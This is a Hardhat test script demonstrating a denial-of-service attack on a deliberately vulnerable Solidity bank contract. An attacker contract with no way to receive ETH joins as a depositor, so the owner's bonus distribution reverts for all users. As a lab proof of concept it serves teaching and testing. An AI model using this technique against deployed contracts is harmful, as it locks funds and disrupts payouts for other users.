const { expect } = require("chai");
const { ethers } = require("hardhat");

describe("DoS attack on VulnerableBank", function () {
  it("blocks distributeBonus for everyone once the attacker is a depositor", async function () {
    const [owner, alice, bob] = await ethers.getSigners();

    const Bank = await ethers.getContractFactory("VulnerableBank");
    const bank = await Bank.deploy();
    await bank.waitForDeployment();
    const bankAddress = await bank.getAddress();

    await bank.connect(alice).deposit({ value: ethers.parseEther("1") });
    await bank.connect(bob).deposit({ value: ethers.parseEther("1") });

    // distributeBonus works fine before the attacker joins
    await expect(
      bank.connect(owner).distributeBonus({ value: ethers.parseEther("0.2") })
    ).to.not.be.reverted;
    console.log("Bonus distribution succeeded before the attack");

    const Attacker = await ethers.getContractFactory("DosAttacker");
    const dos = await Attacker.deploy(bankAddress);
    await dos.waitForDeployment();

    // Attacker joins as a depositor, but its contract has no receive()/fallback(),
    // so any ETH sent to it will always fail
    await dos.joinAsDepositor({ value: ethers.parseEther("1") });

    // Now distributeBonus reverts because the attacker can never be paid
    await expect(
      bank.connect(owner).distributeBonus({ value: ethers.parseEther("0.3") })
    ).to.be.reverted;
    console.log("Bonus distribution now reverts for every depositor, permanently");
  });
});